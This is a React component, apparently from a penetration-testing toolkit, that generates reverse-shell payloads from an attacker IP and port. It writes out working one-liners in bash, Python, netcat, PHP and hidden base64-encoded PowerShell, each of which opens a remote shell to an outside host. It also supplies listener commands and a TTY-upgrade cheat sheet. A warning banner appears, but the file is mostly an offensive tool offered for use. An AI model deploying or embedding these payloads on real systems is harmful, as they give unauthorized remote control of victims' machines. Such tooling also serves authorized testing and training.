import React, { useState } from 'react';
import { Terminal, Copy, Check, ShieldCheck, Zap, Sliders, Globe, AlertTriangle } from 'lucide-react';
import { useTranslation } from 'react-i18next';
import { TargetVariables } from '../services/storage';

interface ReverseShellBuilderProps {
  targetVars: TargetVariables;
  onUpdateVars: (vars: TargetVariables) => void;
}

export const ReverseShellBuilder: React.FC<ReverseShellBuilderProps> = ({
  targetVars,
  onUpdateVars,
}) => {
  const { t } = useTranslation();
  const [ip, setIp] = useState(targetVars.attackerIp || '10.10.14.5');
  const [port, setPort] = useState(targetVars.attackerPort || '4444');
  const [shellType, setShellType] = useState<'/bin/bash' | '/bin/sh' | 'cmd.exe' | 'powershell.exe'>('/bin/bash');
  const [urlEncode, setUrlEncode] = useState(false);
  const [copiedId, setCopiedId] = useState<string | null>(null);

  const handleCopy = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  const handleSaveToGlobal = () => {
    onUpdateVars({
      ...targetVars,
      attackerIp: ip,
      attackerPort: port,
    });
  };

  // Raw reverse shells (kept intact and untranslated)
  const bashTcp = `bash -i >& /dev/tcp/${ip}/${port} 0>&1`;
  const bash196 = `0<&196;exec 196<>/dev/tcp/${ip}/${port}; sh <&196 >&196 2>&196`;
  const python3 = `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("${shellType}")'`;
  const ncMkfifo = `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|${shellType} -i 2>&1|nc ${ip} ${port} >/tmp/f`;
  const ncTraditional = `nc -e ${shellType} ${ip} ${port}`;
  const phpProc = `php -r '$sock=fsockopen("${ip}",${port});exec("${shellType} -i <&3 >&3 2>&3");'`;

  const psRaw = `$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
  const psEncoded = `powershell -nop -w hidden -e ${btoa(unescape(encodeURIComponent(psRaw)))}`;

  const shells = [
    {
      id: 'bash-tcp',
      name: t('shells.bashTcpName'),
      cmd: bashTcp,
      platform: 'Linux',
    },
    {
      id: 'bash-196',
      name: t('shells.bash196Name'),
      cmd: bash196,
      platform: 'Linux',
    },
    {
      id: 'python3-pty',
      name: t('shells.python3PtyName'),
      cmd: python3,
      platform: 'Cross-Platform',
    },
    {
      id: 'nc-fifo',
      name: t('shells.ncFifoName'),
      cmd: ncMkfifo,
      platform: 'Linux',
    },
    {
      id: 'nc-trad',
      name: t('shells.ncTradName'),
      cmd: ncTraditional,
      platform: 'Linux',
    },
    {
      id: 'php-exec',
      name: t('shells.phpExecName'),
      cmd: phpProc,
      platform: 'Web',
    },
    {
      id: 'ps-base64',
      name: t('shells.psBase64Name'),
      cmd: psEncoded,
      platform: 'Windows',
    },
  ];

  const listeners = [
    { id: 'nc-listen', title: t('shells.ncListenTitle'), cmd: `nc -lvnp ${port}` },
    { id: 'rlwrap-listen', title: t('shells.rlwrapListenTitle'), cmd: `rlwrap nc -lvnp ${port}` },
    { id: 'pwncat-listen', title: t('shells.pwncatListenTitle'), cmd: `pwncat-cs -lp ${port}` },
  ];

  return (
    <div className="space-y-6">
      {/* Legal & Authorized Testing Banner (Requirement 11) */}
      <div
        role="alert"
        className="p-4 bg-amber-50 dark:bg-amber-950/30 border border-amber-300 dark:border-amber-700/60 rounded-xl flex items-start gap-3 text-xs md:text-sm"
      >
        <AlertTriangle className="w-5 h-5 text-amber-600 dark:text-amber-400 shrink-0 mt-0.5" />
        <div className="space-y-1">
          <h3 className="font-bold text-amber-800 dark:text-amber-300">
            {t('shells.warningTitle')}
          </h3>
          <p className="text-xs text-amber-900/90 dark:text-amber-200/80 leading-relaxed">
            {t('shells.warningDesc')}
          </p>
        </div>
      </div>

      {/* Controls Banner */}
      <div className="p-5 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-xl space-y-4 shadow-sm">
        <div className="flex items-center justify-between flex-wrap gap-3">
          <div className="flex items-center gap-2.5">
            <Zap className="w-5 h-5 text-amber-500 dark:text-amber-400" />
            <h2 className="text-base md:text-lg font-bold text-slate-900 dark:text-white">
              {t('shells.title')}
            </h2>
          </div>
          <button
            type="button"
            onClick={handleSaveToGlobal}
            className="text-xs bg-slate-100 dark:bg-slate-800 hover:bg-slate-200 dark:hover:bg-slate-700 text-slate-800 dark:text-slate-200 px-3 py-1.5 rounded-lg border border-slate-300 dark:border-slate-700 transition-colors"
          >
            {t('shells.saveGlobal')}
          </button>
        </div>

        {/* Input Parameters */}
        <div className="grid grid-cols-1 sm:grid-cols-2 md:grid-cols-4 gap-3 pt-1">
          <div>
            <label className="text-xs text-slate-600 dark:text-slate-400 block mb-1">
              {t('shells.lhostLabel')}
            </label>
            <input
              type="text"
              value={ip}
              onChange={(e) => setIp(e.target.value)}
              dir="ltr"
              className="w-full bg-slate-50 dark:bg-slate-950 border border-slate-300 dark:border-slate-700 rounded-lg px-3 py-1.5 text-xs font-mono text-emerald-700 dark:text-emerald-400 focus:outline-none focus:border-emerald-500 text-start"
              placeholder="10.10.14.X"
            />
          </div>

          <div>
            <label className="text-xs text-slate-600 dark:text-slate-400 block mb-1">
              {t('shells.lportLabel')}
            </label>
            <input
              type="text"
              value={port}
              onChange={(e) => setPort(e.target.value)}
              dir="ltr"
              className="w-full bg-slate-50 dark:bg-slate-950 border border-slate-300 dark:border-slate-700 rounded-lg px-3 py-1.5 text-xs font-mono text-amber-700 dark:text-amber-400 focus:outline-none focus:border-amber-500 text-start"
              placeholder="4444"
            />
          </div>

          <div>
            <label className="text-xs text-slate-600 dark:text-slate-400 block mb-1">
              {t('shells.shellTypeLabel')}
            </label>
            <select
              value={shellType}
              onChange={(e) => setShellType(e.target.value as '/bin/bash' | '/bin/sh' | 'cmd.exe' | 'powershell.exe')}
              dir="ltr"
              className="w-full bg-slate-50 dark:bg-slate-950 border border-slate-300 dark:border-slate-700 rounded-lg px-3 py-1.5 text-xs font-mono text-slate-900 dark:text-slate-200 focus:outline-none focus:border-emerald-500 text-start"
            >
              <option value="/bin/bash">/bin/bash (Linux)</option>
              <option value="/bin/sh">/bin/sh (POSIX)</option>
              <option value="powershell.exe">powershell.exe (Windows)</option>
              <option value="cmd.exe">cmd.exe (Windows)</option>
            </select>
          </div>

          <div className="flex items-end">
            <button
              type="button"
              onClick={() => setUrlEncode(!urlEncode)}
              className={`w-full py-1.5 px-3 rounded-lg border text-xs font-medium flex items-center justify-center gap-1.5 transition-colors ${
                urlEncode
                  ? 'bg-cyan-50 dark:bg-cyan-500/10 text-cyan-700 dark:text-cyan-400 border-cyan-300 dark:border-cyan-500/30'
                  : 'bg-slate-50 dark:bg-slate-950 text-slate-600 dark:text-slate-400 border-slate-300 dark:border-slate-800 hover:text-slate-900 dark:hover:text-white'
              }`}
            >
              <Globe className="w-3.5 h-3.5" />
              <span>{urlEncode ? t('shells.urlEncodeOn') : t('shells.urlEncodeOff')}</span>
            </button>
          </div>
        </div>
      </div>

      {/* Listeners Section */}
      <div className="space-y-3">
        <h3 className="text-xs font-bold text-slate-900 dark:text-white flex items-center gap-2">
          <Terminal className="w-4 h-4 text-emerald-600 dark:text-emerald-400" />
          <span>{t('shells.listenersTitle')}</span>
        </h3>
        <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
          {listeners.map((l) => (
            <div
              key={l.id}
              className="p-3 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg space-y-2 flex flex-col justify-between shadow-sm"
            >
              <div className="flex items-center justify-between text-xs text-slate-700 dark:text-slate-300">
                <span className="font-semibold">{l.title}</span>
                <button
                  type="button"
                  onClick={() => handleCopy(l.cmd, l.id)}
                  aria-label={`Copy listener: ${l.title}`}
                  className="p-1 text-slate-500 dark:text-slate-400 hover:text-slate-900 dark:hover:text-white rounded hover:bg-slate-100 dark:hover:bg-slate-800 transition-colors"
                >
                  {copiedId === l.id ? (
                    <Check className="w-3.5 h-3.5 text-emerald-500 dark:text-emerald-400" />
                  ) : (
                    <Copy className="w-3.5 h-3.5" />
                  )}
                </button>
              </div>
              <div
                className="p-2 bg-slate-950 rounded font-mono text-xs text-amber-300 select-all overflow-x-auto text-start"
                dir="ltr"
              >
                {l.cmd}
              </div>
            </div>
          ))}
        </div>
      </div>

      {/* Payloads Section */}
      <div className="space-y-3">
        <h3 className="text-xs font-bold text-slate-900 dark:text-white flex items-center gap-2">
          <Sliders className="w-4 h-4 text-cyan-600 dark:text-cyan-400" />
          <span>{t('shells.payloadsTitle')}</span>
        </h3>
        <div className="space-y-3">
          {shells.map((s) => {
            const finalCmd = urlEncode ? encodeURIComponent(s.cmd) : s.cmd;
            return (
              <div
                key={s.id}
                className="p-3.5 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-xl space-y-2 group hover:border-slate-300 dark:hover:border-slate-700 transition-colors shadow-sm"
              >
                <div className="flex items-center justify-between text-xs">
                  <div className="flex items-center gap-2">
                    <span className="font-bold text-slate-900 dark:text-white">{s.name}</span>
                    <span className="text-slate-400">·</span>
                    <span className="text-xs font-mono text-slate-500 dark:text-slate-400" dir="ltr">
                      {s.platform}
                    </span>
                    {urlEncode && (
                      <>
                        <span className="text-slate-400">·</span>
                        <span className="text-xs text-cyan-600 dark:text-cyan-400 font-mono">URL-Encoded</span>
                      </>
                    )}
                  </div>

                  <button
                    type="button"
                    onClick={() => handleCopy(finalCmd, s.id)}
                    aria-label={`Copy payload ${s.name}`}
                    className="px-2.5 py-1 rounded bg-slate-100 dark:bg-slate-800 hover:bg-emerald-500 hover:text-slate-950 text-slate-700 dark:text-slate-200 text-xs font-medium flex items-center gap-1.5 transition-colors"
                  >
                    {copiedId === s.id ? (
                      <>
                        <Check className="w-3.5 h-3.5 text-emerald-500 group-hover:text-slate-950" />
                        <span>{t('detail.copied')}</span>
                      </>
                    ) : (
                      <>
                        <Copy className="w-3.5 h-3.5 text-slate-500 dark:text-slate-400 group-hover:text-slate-950" />
                        <span>{t('shells.copyPayload')}</span>
                      </>
                    )}
                  </button>
                </div>

                <div
                  className="p-2.5 bg-slate-950 rounded-lg font-mono text-xs text-emerald-400 select-all overflow-x-auto whitespace-pre-wrap break-all text-start"
                  dir="ltr"
                >
                  {finalCmd}
                </div>
              </div>
            );
          })}
        </div>
      </div>

      {/* TTY Upgrade Cheat Sheet */}
      <div className="p-4 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-xl space-y-2 shadow-sm">
        <h3 className="text-xs font-bold text-slate-900 dark:text-white flex items-center gap-2">
          <ShieldCheck className="w-4 h-4 text-emerald-600 dark:text-emerald-400" />
          <span>{t('shells.ttyTitle')}</span>
        </h3>
        <p className="text-xs text-slate-600 dark:text-slate-400 leading-relaxed">
          {t('shells.ttyDesc')}
        </p>

        <div
          className="p-3 bg-slate-950 rounded-lg font-mono text-xs text-slate-300 space-y-1 select-all text-start"
          dir="ltr"
        >
          <div>python3 -c &apos;import pty; pty.spawn(&quot;/bin/bash&quot;)&apos;</div>
          <div className="text-amber-400"># Press Ctrl + Z to background the shell</div>
          <div>stty raw -echo; fg</div>
          <div className="text-amber-400"># Press Enter twice, then run:</div>
          <div>export TERM=xterm-256color</div>
          <div>stty rows 38 columns 116</div>
        </div>
      </div>
    </div>
  );
};
